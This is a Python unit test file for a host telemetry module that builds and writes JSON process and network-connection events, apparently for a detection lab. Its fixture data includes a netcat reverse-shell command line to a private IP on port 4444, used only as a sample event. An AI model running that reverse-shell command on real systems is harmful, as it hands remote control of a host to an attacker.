"""Tests of lib/host_telemetry.py: the host events the poste agent writes."""

import json
import tempfile
import unittest
from pathlib import Path

from lib.host_telemetry import HostEvent, new_process, outbound_conn, write_event


class TestHostEvent(unittest.TestCase):
    def test_new_process_builds_a_valid_event(self):
        event = new_process(
            timestamp_ms=1_760_000_000_000,
            host="cible-poste",
            pid=4242,
            ppid=1,
            user="victime",
            exe="/bin/nc",
            cmdline="nc 10.10.0.66 4444 -e /bin/sh",
        )
        self.assertEqual(event.type, "new_process")
        self.assertEqual(
            json.loads(event.to_json()),
            {
                "type": "new_process",
                "timestamp_ms": 1_760_000_000_000,
                "host": "cible-poste",
                "pid": 4242,
                "ppid": 1,
                "user": "victime",
                "exe": "/bin/nc",
                "cmdline": "nc 10.10.0.66 4444 -e /bin/sh",
            },
        )

    def test_outbound_conn_builds_a_valid_event(self):
        event = outbound_conn(
            timestamp_ms=1_760_000_000_500,
            host="cible-poste",
            pid=4242,
            proc="nc",
            dest_ip="10.10.0.66",
            dest_port=4444,
            proto="tcp",
        )
        self.assertEqual(event.type, "outbound_conn")
        data = json.loads(event.to_json())
        self.assertEqual(data["dest_ip"], "10.10.0.66")
        self.assertEqual(data["dest_port"], 4444)
        self.assertEqual(data["proto"], "tcp")

    def test_to_json_is_a_single_compact_line(self):
        line = new_process(
            timestamp_ms=1, host="h", pid=2, ppid=1, user="u", exe="/bin/sh", cmdline="sh"
        ).to_json()
        self.assertNotIn("\n", line)
        self.assertNotIn(", ", line)

    def test_unknown_type_is_rejected(self):
        with self.assertRaisesRegex(ValueError, "type"):
            HostEvent(type="mystery", timestamp_ms=1, host="h", data={}).to_json()

    def test_missing_field_is_rejected(self):
        with self.assertRaisesRegex(ValueError, "cmdline"):
            HostEvent(
                type="new_process",
                timestamp_ms=1,
                host="h",
                data={"pid": 2, "ppid": 1, "user": "u", "exe": "/bin/sh"},
            ).to_json()

    def test_negative_timestamp_is_rejected(self):
        with self.assertRaisesRegex(ValueError, "timestamp_ms"):
            outbound_conn(
                timestamp_ms=-1, host="h", pid=2, proc="nc", dest_ip="10.0.0.1", dest_port=53, proto="udp"
            )

    def test_write_event_appends_one_json_line(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "poste" / "agent.jsonl"
            write_event(
                new_process(timestamp_ms=1, host="h", pid=2, ppid=1, user="u", exe="/a", cmdline="a"),
                path,
            )
            write_event(
                outbound_conn(timestamp_ms=2, host="h", pid=2, proc="a", dest_ip="10.0.0.1", dest_port=80, proto="tcp"),
                path,
            )
            lines = path.read_text(encoding="utf-8").splitlines()
            self.assertEqual(len(lines), 2)
            self.assertEqual(json.loads(lines[0])["type"], "new_process")
            self.assertEqual(json.loads(lines[1])["type"], "outbound_conn")


if __name__ == "__main__":
    unittest.main()
